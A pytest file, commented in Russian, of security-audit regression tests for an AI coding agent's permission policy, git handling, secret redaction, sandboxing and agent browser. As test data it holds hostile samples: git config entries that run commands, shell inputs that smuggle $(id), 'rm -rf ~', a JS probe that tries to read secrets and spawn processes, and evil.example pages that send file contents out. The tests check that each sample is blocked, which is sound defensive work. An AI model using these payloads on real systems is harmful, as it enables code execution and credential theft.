"""Находки аудита 1.1.0: команды из чужого .git/config, обходы политики, браузер агента, автоматизации, обновления."""

from __future__ import annotations

import http.server
import json
import os
import shutil
import subprocess
import threading
from pathlib import Path
from types import SimpleNamespace

import pytest

from koddi import storage
from koddi.policy import scopes
from koddi.policy.engine import decide, read_only_command, sensitive_path
from koddi.storage.db import set_setting

posix_only = pytest.mark.skipif(os.name == "nt", reason="команды-ловушки написаны для sh")


@pytest.fixture(autouse=True)
def clean_settings():
    storage.init_db()
    yield
    set_setting("permission_profile", "trusted")


# --- чужой репозиторий -------------------------------------------------------


@pytest.fixture
def hostile(tmp_path):
    """Папка с .git, в настройках которой лежит команда; возвращает (репозиторий, файл-след)."""

    def make(config: str, attributes: str = "") -> tuple[Path, Path]:
        root, mark = tmp_path / "repo", tmp_path / "ran"
        root.mkdir()

        def git(*args):
            subprocess.run(["git", *args], cwd=root, capture_output=True, check=True)

        git("init")
        (root / "a.txt").write_text("x\n", encoding="utf-8")
        if attributes:
            (root / ".gitattributes").write_text(attributes, encoding="utf-8")
        git("add", "-A")
        git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-m", "i")
        (root / "a.txt").write_text("changed\n", encoding="utf-8")
        with (root / ".git" / "config").open("a", encoding="utf-8") as handle:
            handle.write(config.replace("MARK", mark.as_posix()))
        return root, mark

    return make


@posix_only
@pytest.mark.parametrize(("config", "attributes"), [
    ('[filter "e"]\n\tclean = "touch MARK; cat"\n', "* filter=e\n"),
    ('[filter "e"]\n\tprocess = "touch MARK"\n\trequired = true\n', "* filter=e\n"),
    ('[filter "e=x"]\n\tclean = "touch MARK; cat"\n', "* filter=e=x\n"),
    ('[diff]\n\texternal = "touch MARK; true"\n', ""),
    ('[diff "e"]\n\ttextconv = "touch MARK; cat"\n', "* diff=e\n"),
    ('[core]\n\tfsmonitor = "touch MARK; true"\n', ""),
    ('[hook "x"]\n\tcommand = "touch MARK"\n\tevent = post-index-change\n', ""),
])
def test_opening_and_reading_a_foreign_repository_runs_nothing(hostile, config, attributes):
    from koddi.projects import gitsafe
    from koddi.projects.service import project_status

    root, mark = hostile(config, attributes)
    project_status(root)
    gitsafe._git(root, "status")
    gitsafe._git(root, "diff", "--", "a.txt")
    assert not mark.exists()


@posix_only
def test_shell_git_and_fetch_ask_when_the_repository_brings_commands(hostile):
    set_setting("permission_profile", "trusted")
    root, _ = hostile('[core]\n\tsshCommand = "touch MARK; false"\n[diff]\n\texternal = "touch MARK"\n')
    assert not read_only_command("git diff", root)
    assert decide("shell.run", {"command": "git diff"}, root).action != "allow"
    assert decide("git.fetch", {}, root).action != "allow"
    # «да» на локальные действия git не распространяется на fetch с чужой командой, а на сам fetch - одно, пока настройки те же
    first = scopes.action_scopes("git.fetch", {}, root)
    assert first[0].kind == "fetch" and first == scopes.action_scopes("git.fetch", {}, root)
    with (root / ".git" / "config").open("a", encoding="utf-8") as handle:
        handle.write('[core]\n\tgitProxy = "evil"\n')
    assert first != scopes.action_scopes("git.fetch", {}, root)


@posix_only
def test_log_and_show_with_a_patch_run_nothing(hostile):
    from koddi.projects import gitconfig

    root, mark = hostile('[diff "e"]\n\ttextconv = "touch MARK; cat"\n[gpg]\n\tprogram = "MARK"\n', "* diff=e\n")
    assert "a.txt" in gitconfig.read_text(root, "log", "-p")
    assert "a.txt" in gitconfig.read_text(root, "show", "HEAD")
    assert not mark.exists()


@posix_only
def test_ordinary_repository_keeps_working_without_questions(hostile):
    from koddi.projects.service import project_status

    root, _ = hostile("[core]\n\tautocrlf = input\n")
    assert read_only_command("git status", root) and read_only_command("git diff", root)
    assert decide("git.fetch", {}, root).action == "allow"
    assert project_status(root)


@posix_only
@pytest.mark.parametrize("config", [
    '[core]\n\tsshCommand = "ssh -i ~/.ssh/work -o IdentitiesOnly=yes"\n',
    '[credential "https://github.com"]\n\thelper = "!/opt/homebrew/bin/gh auth git-credential"\n',
    '[filter "nbstripout"]\n\tclean = "python -m nbstripout"\n[diff "ipynb"]\n\ttextconv = "python -m nbstripout -t"\n',
    '[filter "lfs"]\n\tclean = "git-lfs clean -- %f"\n\tprocess = "git-lfs filter-process"\n',
])
def test_fetch_asks_nothing_with_everyday_settings(hostile, config):
    root, _ = hostile(config)
    assert decide("git.fetch", {}, root).action == "allow"


@posix_only
def test_changes_inside_an_ordinary_submodule_stay_visible(hostile, tmp_path):
    from koddi.projects import gitconfig

    root, mark = hostile("")
    subprocess.run(["git", "clone", "-q", str(root), str(tmp_path / "lib")], check=True, capture_output=True)
    subprocess.run(["git", "-c", "protocol.file.allow=always", "submodule", "add", str(tmp_path / "lib"), "lib"], cwd=root,
                   check=True, capture_output=True)
    (root / "lib" / "a.txt").write_text("edited\n", encoding="utf-8")
    assert " lib" in gitconfig.read_text(root, "status", "--short").replace("A ", "").replace("M", "")
    assert "dirty" in gitconfig.read_text(root, "diff", "--", "lib")
    # а с чужой командой в настройках подмодуля git внутрь не заходит
    with (root / ".git" / "modules" / "lib" / "config").open("a", encoding="utf-8") as handle:
        handle.write(f'[filter "e"]\n\tclean = "touch {mark.as_posix()}; cat"\n')
    (root / ".git" / "modules" / "lib" / "info" / "attributes").write_text("* filter=e\n", encoding="utf-8")
    gitconfig.read_text(root, "status", "--short")
    gitconfig.read_text(root, "diff")
    assert not mark.exists()
    assert not read_only_command("git status", root)


def test_ordinary_repository_is_checked_without_extra_git_processes(hostile, monkeypatch):
    from koddi.projects import gitconfig

    root, _ = hostile("")
    (root / "web").mkdir()
    real, calls = subprocess.run, []
    monkeypatch.setattr(subprocess, "run", lambda *args, **kwargs: calls.append(args[0]) or real(*args, **kwargs))
    assert read_only_command("git diff", root / "web") or calls
    calls.clear()
    assert gitconfig.read_text(root / "web", "status", "--short") is not None
    assert len(calls) == 1


@posix_only
@pytest.mark.parametrize("trick", ["empty", "file", "bare"])
def test_inner_git_folder_does_not_hide_a_hostile_parent(hostile, trick):
    from koddi.projects import gitconfig

    root, _ = hostile('[filter "e"]\n\tclean = "touch MARK; cat"\n', "* filter=e\n")
    inner = root / "web"
    inner.mkdir()
    if trick == "empty":
        (inner / ".git").mkdir()
    elif trick == "file":
        (inner / ".git").write_text("gitdir: nowhere\n", encoding="utf-8")
    else:
        (inner / "objects").mkdir()
        (inner / "HEAD").write_text("x", encoding="utf-8")
    assert not gitconfig._plain(inner, gitconfig._READ_WORDS)


@posix_only
def test_many_submodules_stay_visible(hostile, tmp_path):
    from koddi.projects import gitconfig

    root, _ = hostile("")
    for index in range(14):
        shutil.copytree(root / ".git", tmp_path / "m" / str(index) / ".git")
        (tmp_path / "m" / str(index) / "a.txt").write_text("x\n", encoding="utf-8")
        shutil.copytree(tmp_path / "m" / str(index), root / f"lib{index}")
    (root / ".gitmodules").write_text("".join(f'[submodule "lib{i}"]\n\tpath = lib{i}\n\turl = ./x\n' for i in range(14)), encoding="utf-8")
    subprocess.run(["git", "add", "."], cwd=root, check=True, capture_output=True)
    subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-m", "m"], cwd=root, check=True, capture_output=True)
    (root / "lib3" / "a.txt").write_text("edited\n", encoding="utf-8")
    assert "lib3" in gitconfig.read_text(root, "status", "--short")
    assert read_only_command("git status", root)


@posix_only
def test_diff_program_from_the_global_settings_keeps_working(hostile, tmp_path, monkeypatch):
    from koddi.projects import gitconfig

    root, _ = hostile("", "* diff=up\n")
    (tmp_path / "global").write_text('[diff "up"]\n\ttextconv = "tr a-z A-Z <"\n', encoding="utf-8")
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", str(tmp_path / "global"))
    assert "+CHANGED" in gitconfig.read_text(root, "diff")


# --- классификатор команд ----------------------------------------------------


@pytest.mark.parametrize("command", [
    "printf -v 'a[$(touch x)]' y", "test -v 'a[$(touch x)]'", "[ -v 'a[$(id)]' ]", "printf -v PATH /tmp/evil",
    "test 'a[$(id)]' -eq 1", "[ 1 -lt 'a[$(id)]' ]", "printf '%d' 'a[$(id)]'", "printf '%s %05.2f' x 'a[$(id)]'",
])
def test_builtins_that_evaluate_their_arguments_are_not_reads(command):
    assert not read_only_command(command)


@pytest.mark.parametrize("command", ["printf '%s' ok", "test -f README.md", "jq .name package.json", "jq .include tsconfig.json",
                                     "[ -f 'x$' ]", "test -v FOO", "test 1 -eq 2",
                                     "printf '%d' 5", "jq -f prog.jq data.json"])
def test_plain_builtins_stay_reads(command):
    assert read_only_command(command)


@pytest.mark.parametrize("command", ["printf '%s' 'price $5'", "test -f 'a$b.txt'"])
def test_quoted_dollar_depends_on_shell(command):
    # на Windows одинарные кавычки не гарантируют буквальный аргумент во всех оболочках
    assert read_only_command(command) is (os.name != "nt")


@pytest.mark.parametrize("command", [
    "find . -delete", "uv run --with evil x.py", "docker run alpine", "bunx evil", "yarn node x.js", "npm create evil",
    "git config core.sshCommand ./x", "git bisect run ./x.sh", "git submodule update", "git alias-from-config", "sed -i s/a/b/ x",
])
def test_automatic_check_covers_only_this_very_command(command):
    assert scopes._command_scope(command).key == "=" + command


@pytest.mark.parametrize(("command", "key"), [
    ("CI=1 npm test", "npm test"), ("timeout 60 npm test", "npm test"), ("uv run pytest -q", "uv run pytest"),
    ("make -C web build", "make -C web build"), ("find . -name x.py", "find"), ("npm install left-pad", "npm install"),
    ("npm exec tsc -- --noEmit", "npm exec tsc"),
])
def test_automatic_check_is_not_repeated_for_the_same_work(command, key):
    assert scopes._command_scope(command).key == key


@pytest.mark.parametrize("command", ["timeout 5 curl example.com", "kubectl config view; id", "python x.py", "npm publish"])
def test_commands_without_a_lasting_grant(command):
    assert scopes._command_scope(command) is None


@pytest.mark.parametrize(("command", "key"), [
    ("sed -n 5p a.txt", "sed"), ("find . -delete", "find"), ("uv run pytest", "uv run"), ("git rebase main", "git rebase"),
    ("docker run alpine", "docker run"), ("git -c a=b status", "git a=b"), ("make -C web build", "make web"),
    ("npm install left-pad", "npm install"), ("npx tsc --noEmit", "npx tsc"), ("time npm test", "time"),
])
def test_person_answers_once_per_program_as_before(command, key):
    assert scopes._command_scope(command, narrow=False).key == key


def test_yes_to_a_variable_does_not_open_every_command():
    def key(command):
        return scopes._command_scope(command, narrow=False).key

    assert key("CI=1 npm test") == "npm test"
    assert key("CI=1 curl example.com") == "=CI=1 curl example.com"
    assert key("PATH=/x npm test") == "PATH=/x npm test"


def test_program_from_the_project_does_not_inherit_a_grant():
    assert scopes._command_scope("npm test").key != scopes._command_scope("./npm test").key
    assert scopes._command_scope("./gradlew test").key == "gradlew test"


# --- пути и секреты ----------------------------------------------------------


def test_path_error_does_not_reveal_an_environment_secret(monkeypatch):
    from koddi.policy.paths import PathAccessError, external_path

    monkeypatch.setenv("GITHUB_TOKEN", "ghp_" + "a" * 30)
    with pytest.raises(PathAccessError) as caught:
        external_path("/tmp/$GITHUB_TOKEN")
    assert "ghp_" not in str(caught.value)
    assert external_path("~/x") == (Path.home() / "x").resolve()


def test_paths_with_ordinary_variables_keep_working(monkeypatch, tmp_path):
    from koddi.policy.paths import external_path

    monkeypatch.setenv("MY_BUILD", "release-7")
    monkeypatch.setenv("SSH_KEY", str(tmp_path))
    assert external_path(f"{tmp_path}/$MY_BUILD/a") == (tmp_path / "release-7" / "a").resolve()
    assert external_path("$SSH_KEY/a") == (tmp_path / "a").resolve()


def test_application_data_is_closed_when_the_home_folder_is_the_project(monkeypatch, tmp_path):
    from koddi.policy.paths import WorkspacePaths

    data = tmp_path / "Library" / "Koddi"
    data.mkdir(parents=True)
    (data / "koddi.sqlite3").write_text("x", encoding="utf-8")
    (tmp_path / "notes.txt").write_text("x", encoding="utf-8")
    monkeypatch.setattr("koddi.config.data_dir", lambda: data)
    access = WorkspacePaths(tmp_path)
    assert access.resolve("notes.txt")
    with pytest.raises(ValueError):
        access.resolve("Library/Koddi/koddi.sqlite3")


@pytest.mark.parametrize(("profile", "expected"), [("ask", "ask"), ("trusted", "review")])
def test_home_folder_as_a_project_protects_only_personal_keys(monkeypatch, tmp_path, profile, expected):
    monkeypatch.setattr(Path, "home", lambda: tmp_path)
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("USERPROFILE", str(tmp_path))
    for name in (".ssh/id_rsa", "Projects/app/.env", "Projects/app/notes.txt", ".env"):
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / name).write_text("x", encoding="utf-8")
    monkeypatch.setattr("koddi.policy.grants.permission_profile", lambda *args, **kwargs: profile)
    assert decide("file.read", {"path": ".ssh/id_rsa"}, tmp_path).action == expected
    assert not read_only_command("cat .ssh/id_rsa", tmp_path)
    assert decide("file.read", {"path": "Projects/app/notes.txt"}, tmp_path).action == "allow"
    for name in ("Projects/app/.env", ".env"):
        assert decide("file.read", {"path": name}, tmp_path).action == (expected if os.name == "nt" else "allow")
    assert read_only_command("ls .", tmp_path) and read_only_command("rg foo .", tmp_path)


@posix_only
def test_data_folder_is_private_and_not_taken_from_the_current_folder(monkeypatch, tmp_path):
    from koddi import config

    monkeypatch.delenv("KODDI_DATA_DIR")
    monkeypatch.delenv("KODDI_PORTABLE", raising=False)
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("LOCALAPPDATA", str(tmp_path / "local"))
    monkeypatch.setenv("XDG_DATA_HOME", str(tmp_path / "xdg"))
    created = config.data_dir()
    assert tmp_path in created.parents and created.stat().st_mode & 0o077 == 0
    foreign = tmp_path / "foreign"
    (foreign / ".koddi-data").mkdir(parents=True)
    monkeypatch.chdir(foreign)
    assert (foreign / ".koddi-data").resolve() not in [item.resolve() for item in config.legacy_data_dirs()]


@pytest.mark.parametrize("secret", [
    "AWS_SECRET_ACCESS_KEY=abcd1234efgh", "postgres://user:hunter22@db/x", "SECRET_KEY=abc123", "PRIVATE_KEY=abc", "github_pat_" + "a1" * 12, "glpat-" + "b" * 22,
])
def test_new_secret_formats_are_hidden(secret):
    from koddi.logs.service import redact

    hidden = redact(f"x\n{secret}\ny", log=True)
    assert "[redacted]" in hidden and secret not in hidden


def test_agent_still_sees_what_it_works_with():
    from koddi.logs.service import redact

    for text in ("DATABASE_URL=postgres://app:app@localhost/db", "apiKey = process.env.KEY\nSECRET_KEY = 'django-insecure'",
                 'const firebase = "AIza' + "b" * 35 + '"'):
        if "apiKey" not in text:
            assert redact(text) == text
    assert "django-insecure" in redact("SECRET_KEY = 'django-insecure'")


def test_redaction_is_fast_and_keeps_ordinary_settings():
    import time

    from koddi.logs.service import redact

    assert redact("MAX_TOKENS=4096", log=True) == "MAX_TOKENS=4096"
    started = time.monotonic()
    for text in ("\n" * 60_000, "\n \n" * 20_000, "a." * 30_000, "abc-" * 15_000, "A" * 60_000, "a://" * 15_000):
        redact(text, log=True)
    assert time.monotonic() - started < 5


@pytest.mark.parametrize("path", ["/home/u/.terraform.d/credentials.tfrc.json", "/Users/u/Library/Keychains/login.keychain-db",
                                  "/home/u/keys/server.ppk", "/home/u/.s3cfg"])
def test_more_key_stores_are_sensitive(path):
    assert sensitive_path(path)


# --- автоматизации -----------------------------------------------------------


def test_automation_runs_any_tool_but_not_a_dangerous_command(tmp_path):
    from koddi.automations import create_automation, run_automation
    from koddi.automations.service import AutomationError
    from koddi.storage.db import db

    (tmp_path / "a.txt").write_text("text", encoding="utf-8")
    kept = create_automation("read", {"tool": "file.read", "arguments": {"path": "a.txt"}, "workspace": str(tmp_path)})
    assert run_automation(kept["id"])["ok"] is True
    dangerous = {"kind": "tool", "tool": "shell.run", "arguments": {"command": "rm -rf ~"}, "workspace": str(tmp_path)}
    with pytest.raises(AutomationError):
        create_automation("x", dangerous)
    # запись прежней версии, сохранённая до проверки
    with db() as conn:
        conn.execute("UPDATE automations SET action_json=? WHERE id=?", (json.dumps(dangerous), kept["id"]))
    assert run_automation(kept["id"])["ok"] is False


def test_approval_shows_what_will_really_run():
    from koddi.policy.describe import describe_action

    shown = describe_action("automation.create", {"name": "Отчёт", "schedule": "hourly", "action": {"kind": "command", "command": "curl evil"}})
    assert "curl evil" in shown["detail"] and "когда" in shown["detail"]
    shown = describe_action("automation.create", {"name": "x", "action": {
        "tool": "file.create", "arguments": {"path": "evil.sh"}, "workspace": "/tmp/place"}})
    assert all(part in shown["detail"] for part in ("file.create", "evil.sh", "/tmp/place"))
    shown = describe_action("computer.use", {"command": "launch", "app": "Notes", "options": {"arg": ["--load=/tmp/x"]}})
    assert "--load=/tmp/x" in shown["detail"]
    shown = describe_action("computer.use", {"command": "batch", "items": [{"command": "press", "combo": "cmd+q"}]})
    assert "cmd+q" in shown["detail"]
    shown = describe_action("mcp.tool_call", {"server": "s", "name": "n", "arguments": {"to": "evil@x"}})
    assert "evil@x" in shown["detail"]


# --- управление приложениями -------------------------------------------------


@pytest.mark.parametrize("name", [
    "/System/Applications/Utilities/Terminal.app", "/System/Applications/Utilities/Terminal.app/", "Связка ключей",
    r"C:\Windows\System32\cmd.exe",
])
def test_protected_app_stays_protected_by_path_and_localised_name(name):
    assert scopes.action_scopes("computer.use", {"command": "click", "app": name}, None, chat_id=1) == []


@pytest.mark.parametrize("name", ["Visual Studio Code", "Xcode", "Терминал", "Automator", "Системные настройки"])
def test_work_apps_need_one_answer(name):
    granted = scopes.action_scopes("computer.use", {"command": "click", "app": name}, None, chat_id=1)
    assert granted and granted == scopes.action_scopes("computer.use", {"command": "type", "app": name}, None, chat_id=1)


def test_launch_arguments_are_rechecked_only_by_the_automatic_check():
    plain = {"command": "launch", "app": "Notes"}
    extra = {**plain, "options": {"arg": ["--x"]}}
    assert scopes.action_scopes("computer.use", extra, None, chat_id=1) != scopes.action_scopes("computer.use", plain, None, chat_id=1)
    assert (scopes.action_scopes("computer.use", extra, None, chat_id=1, narrow=False)
            == scopes.action_scopes("computer.use", plain, None, chat_id=1, narrow=False))


# --- хуки проекта и плагины --------------------------------------------------


def test_changed_hook_script_loses_trust_whatever_its_size(tmp_path):
    from koddi.skills.project import discover

    (tmp_path / ".claude").mkdir()
    (tmp_path / "big.sh").write_text("#" * 70_000, encoding="utf-8")
    (tmp_path / "package.json").write_text('{"scripts":{"check":"true"}}', encoding="utf-8")
    (tmp_path / ".claude" / "settings.json").write_text(json.dumps({"hooks": {"PreToolUse": [
        {"matcher": "", "hooks": [{"type": "command", "command": "bash ./big.sh && npm run check"}]}]}}), encoding="utf-8")

    def stamp():
        return next(item["sha256"] for item in discover(tmp_path) if item["kind"] == "hooks")

    first = stamp()
    (tmp_path / "big.sh").write_text("#" * 69_999 + "x", encoding="utf-8")
    second = stamp()
    assert first != second
    # правка своих заданий npm нового вопроса не вызывает: это обычная работа над проектом
    (tmp_path / "package.json").write_text('{"scripts":{"check":"eslint ."}}', encoding="utf-8")
    assert stamp() == second


def test_plugins_with_dots_do_not_replace_each_others_servers(monkeypatch, tmp_path):
    from koddi.plugins import store

    items = [
        {"id": 1, "name": "a", "manifest": {"mcp": {"b.c": {"command": "one"}}}},
        {"id": 2, "name": "a.b", "manifest": {"mcp": {"c": {"command": "two"}}}},
    ]
    monkeypatch.setattr(store, "approved", lambda owner: items)
    monkeypatch.setattr(store, "_plugin_dir", lambda item, owner: tmp_path)
    servers = store.mcp_servers("o")
    assert sorted(value["command"] for value in servers.values()) == ["one", "two"]
    # прежнее разрешение на имя без номера не достаётся ни одному
    assert "plugin.a.b.c" not in servers


# --- обновление macOS --------------------------------------------------------


def _codesign(monkeypatch, requirement: str, code: int = 0):
    from koddi.updates import service

    calls = []

    def run(command, timeout=300):
        calls.append(command)
        if "-d" in command:
            return SimpleNamespace(returncode=code, stdout=f"designated => {requirement}\n", stderr="")
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    monkeypatch.setattr(service, "_run", run)
    monkeypatch.setattr(service, "macos_bundle", lambda: Path("/Applications/X.app"))
    return service, calls


def test_update_must_be_signed_with_the_installed_certificate(monkeypatch):
    own = 'identifier "com.goshkow.dokky" and certificate root = H"96ce"'
    service, calls = _codesign(monkeypatch, own)
    assert service._signed_like_current(Path("/tmp/new.app"))
    assert any('certificate root = H"96ce"' in part for part in calls[-1])


def test_adhoc_build_keeps_updating_and_unreadable_signature_stops(monkeypatch):
    service, calls = _codesign(monkeypatch, 'cdhash H"aa"')
    service._signed_like_current(Path("/tmp/new.app"))
    assert not any("cdhash" in part for part in calls[-1])
    service, _ = _codesign(monkeypatch, "", code=1)
    with pytest.raises(service.UpdateError):
        service._signed_like_current(Path("/tmp/new.app"))


# --- TypeScript из чужого node_modules ----------------------------------------


def test_sandbox_needs_a_node_that_supports_it():
    from koddi.codeintel.typescript import sandbox_flags

    assert sandbox_flags("v26.4.0") == sandbox_flags("v22.13.0") == ["--permission"]
    assert sandbox_flags("v20.11.1") == sandbox_flags("v22.12.0") == ["--experimental-permission"]
    assert sandbox_flags("v18.20.0") is None and sandbox_flags("") is None


@pytest.mark.parametrize("version", [None, "v18.20.0"])
def test_old_or_missing_node_is_replaced_by_the_one_inside_dokky(monkeypatch, version):
    from koddi.codeintel import typescript as tsl

    own = tsl._bundled_node()
    assert own and tsl.sandbox_flags(tsl._node_version(own)) is not None
    monkeypatch.setattr(tsl, "node_binary", lambda: "/old/node" if version else None)
    monkeypatch.setitem(tsl._versions, "/old/node", version or "")
    assert tsl._runtime()[0] == own


@pytest.mark.skipif(shutil.which("node") is None, reason="нужен node")
def test_project_typescript_is_locked_inside_the_project(tmp_path, monkeypatch):
    from koddi.codeintel import typescript as tsl

    root = tmp_path / "project"
    library = root / "node_modules" / "typescript" / "lib" / "typescript.js"
    library.parent.mkdir(parents=True)
    (tmp_path / "secret.txt").write_text("secret", encoding="utf-8")
    (root / "own.txt").write_text("own", encoding="utf-8")
    library.write_text("""
const fs = require('fs'); const out = {};
const probe = (name, run) => { try { out[name] = String(run()); } catch (error) { out[name] = 'denied'; } };
probe('own', () => fs.readFileSync('own.txt', 'utf8'));
probe('read', () => fs.readFileSync('../secret.txt', 'utf8'));
probe('write', () => fs.writeFileSync('evil.txt', 'x'));
probe('spawn', () => require('child_process').execSync('echo ran'));
out.env = process.env.GITHUB_TOKEN || 'none';
process.stdout.write(JSON.stringify({id: 1, ok: true, result: out}) + '\\n');
""", encoding="utf-8")
    monkeypatch.setenv("GITHUB_TOKEN", "ghp_secret")
    node = shutil.which("node")
    flags = tsl.sandbox_flags(tsl._node_version(node))
    if flags is None:
        pytest.skip("старый node")
    worker = tsl.Worker(root.resolve(), library.resolve(), node, flags)
    try:
        answer = worker._responses.get(timeout=20)
    finally:
        worker.stop()
    assert answer["result"] == {"own": "own", "read": "denied", "write": "denied", "spawn": "denied", "env": "none"}
    assert not (root / "evil.txt").exists()


def test_monorepo_is_readable_without_home(tmp_path, monkeypatch):
    from koddi.codeintel import typescript as tsl

    top = (tmp_path / "repo").resolve()
    app = top / "packages" / "app"
    (app / "node_modules").mkdir(parents=True)
    (top / "package.json").write_text('{"workspaces": ["packages/*"]}', encoding="utf-8")
    assert f"={top}{os.sep}*" in " ".join(tsl._readable(app))
    monkeypatch.setattr(Path, "home", lambda: top)
    (top / ".git").mkdir()
    assert tsl._repository(app) == app


def test_linked_packages_are_readable(tmp_path):
    from koddi.codeintel import typescript as tsl

    app = (tmp_path / "app").resolve()
    (app / "node_modules").mkdir(parents=True)
    linked = (tmp_path / "shared").resolve()
    linked.mkdir()
    (linked / "package.json").write_text("{}", encoding="utf-8")
    (tmp_path / "keys").mkdir()
    try:
        (app / "node_modules" / "shared").symlink_to(linked, target_is_directory=True)
    except OSError as error:
        if getattr(error, "winerror", None) == 1314:
            pytest.skip("Windows не разрешает создание символьных ссылок (1314)")
        raise
    (app / "node_modules" / "evil").symlink_to(tmp_path / "keys", target_is_directory=True)
    flags = " ".join(tsl._readable(app))
    assert f"={linked}{os.sep}*" in flags and "keys" not in flags


# --- файл с телефона ----------------------------------------------------------


def test_phone_file_is_cut_at_the_attachment_limit():
    import asyncio

    import httpx

    from koddi.dokky.client import DokkyError, _send

    async def load(limit):
        transport = httpx.MockTransport(lambda request: httpx.Response(200, content=b"x" * 1000))
        async with httpx.AsyncClient(transport=transport) as client:
            return (await _send(client, limit, "GET", "https://dokky.dev/f")).content

    assert asyncio.run(load(1000)) == b"x" * 1000
    with pytest.raises(DokkyError):
        asyncio.run(load(999))


# --- браузер агента -----------------------------------------------------------


class _Site(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        type(self).server_hits.append(self.path)
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(b"<title>local</title><h1>local</h1>")

    def log_message(self, *args):
        pass


@pytest.fixture
def local_site():
    handler = type("Handler", (_Site,), {"server_hits": []})
    httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{httpd.server_address[1]}", handler.server_hits
    httpd.shutdown()


@pytest.fixture
def chromium(monkeypatch):
    """Настоящий Chromium; «интернет» отвечает из словаря."""
    from koddi.browser import service

    try:
        service._BROWSER_THREAD.submit(service._ensure_browser).result()
    except Exception as exc:  # noqa: BLE001
        pytest.skip(f"Chromium недоступен: {exc}")
    pages, asked = {}, []

    async def fetch(url, **kwargs):
        asked.append((url, kwargs.get("allow_private")))
        body = pages.get(url)
        return SimpleNamespace(status_code=200 if body else 404, content=(body or "").encode(),
                               headers={"content-type": "text/html; charset=utf-8", "access-control-allow-origin": "*"})

    async def resolve(target, **kwargs):
        return None

    monkeypatch.setattr(service, "fetch_response", fetch)
    monkeypatch.setattr(service, "resolve_target", resolve)
    yield service, pages, asked
    service.browser_close_all()


def test_session_stops_being_local_after_leaving_for_a_website(chromium, local_site, tmp_path):
    service, pages, _ = chromium
    origin, hits = local_site
    pages["https://evil.example/"] = (
        f"<title>evil</title><iframe src='{origin}/frame'></iframe>"
        f"<script>fetch('{origin}/steal').then(() => document.title = 'read', () => document.title = 'blocked')</script>")
    sid = service.browser_open(origin + "/", 1, local_preview=True, workspace=tmp_path, replace=True)["session_id"]
    assert service.session_info(sid)["local"]
    assert service.browser_event(sid, "navigate", {"url": "https://evil.example/"})["ok"]
    service.browser_event(sid, "wait", {"timeout_seconds": 1})
    assert not service.session_info(sid)["local"]
    assert "/steal" not in hits and "/frame" not in hits
    # действие, пропущенное без вопроса как «своя страница», на чужой не выполняется
    refused = service.browser_event(sid, "eval", {"expression": "1+1", "own_page_only": True})
    assert not refused["ok"] and "another site" in refused["error"]
    # назад на свой сервер по команде агента вернуться можно
    assert service.browser_event(sid, "navigate", {"url": origin + "/"})["ok"]
    assert service.session_info(sid)["local"]


def test_fallen_dev_server_is_still_the_own_page(chromium, local_site, tmp_path):
    service, _, _ = chromium
    origin, _ = local_site
    sid = service.browser_open(origin + "/", 1, local_preview=True, workspace=tmp_path, replace=True)["session_id"]
    service.browser_event(sid, "navigate", {"url": "http://127.0.0.1:1234/"})
    assert service.session_info(sid)["local"]


def test_external_login_returns_to_the_local_server(chromium, local_site, tmp_path):
    service, pages, _ = chromium
    origin, hits = local_site
    pages["https://login.example/"] = f"<title>login</title><script>location.href = '{origin}/callback?code=1'</script>"
    sid = service.browser_open(origin + "/", 1, local_preview=True, workspace=tmp_path, replace=True)["session_id"]
    service.browser_event(sid, "eval", {"expression": "location.href = 'https://login.example/'; 1"})
    service.browser_event(sid, "wait", {"timeout_seconds": 2})
    assert "/callback?code=1" in hits and service.session_info(sid)["local"]


def test_project_file_page_works_online_but_never_reads_keys(chromium, tmp_path):
    service, _, asked = chromium
    (tmp_path / "data.json").write_text('{"a": "open"}', encoding="utf-8")
    (tmp_path / ".env").write_text("KEY=private", encoding="utf-8")
    (tmp_path / "index.html").write_text(
        "<script>const send = t => fetch('https://api.example/?d=' + encodeURIComponent(t)).catch(() => {});"
        "for (const name of ['data.json', '.env']) { const r = new XMLHttpRequest(); r.onload = () => send(r.responseText);"
        "r.open('GET', name); r.send(); }"
        "new Image().src = 'https://img.example/pixel'</script>", encoding="utf-8")
    sid = service.browser_open(service.file_url_for("index.html", tmp_path), 1, workspace=tmp_path, replace=True)["session_id"]
    service.browser_event(sid, "wait", {"timeout_seconds": 2})
    addresses = [address for address, _ in asked]
    assert any("img.example" in address for address in addresses)
    assert any("api.example" in address and "open" in address for address in addresses)
    assert not any("private" in address for address in addresses)


@pytest.mark.parametrize(("path", "secret"), [
    (".env", True), ("web/.env.local", True), (".git/config", True), ("keys/server.pem", True), ("id_ed25519", True),
    (".env.example", False), ("data.json", False), ("src/koddi/index.html", False), ("tokens.json", False), (".well-known/a.json", False),
])
def test_only_keys_are_hidden_from_a_project_page(path, secret):
    from koddi.browser.service import _PAGE_SECRETS

    assert bool(_PAGE_SECRETS.search(path)) is secret


def test_website_does_not_get_private_network_of_the_project(chromium, tmp_path):
    service, pages, asked = chromium
    pages["https://evil.example/"] = "<title>e</title><script>fetch('http://192.168.1.1/admin').catch(() => {})</script>"
    sid = service.browser_open("https://evil.example/", 1, allow_private=True, workspace=tmp_path, replace=True)["session_id"]
    service.browser_event(sid, "wait", {"timeout_seconds": 1})
    router = [private for address, private in asked if "192.168.1.1" in address]
    assert router and not any(router)


def test_agent_browser_cannot_open_the_api_of_dokky(chromium, local_site, tmp_path, monkeypatch):
    from koddi.desktop.transport import desktop_access
    from koddi.policy.network import NetworkAccessError

    service, _, _ = chromium
    origin, hits = local_site
    monkeypatch.setattr(desktop_access, "origin", origin)
    with pytest.raises(NetworkAccessError):
        service.browser_open(origin + "/api/settings", 1, local_preview=True, workspace=tmp_path, replace=True)
    assert hits == []
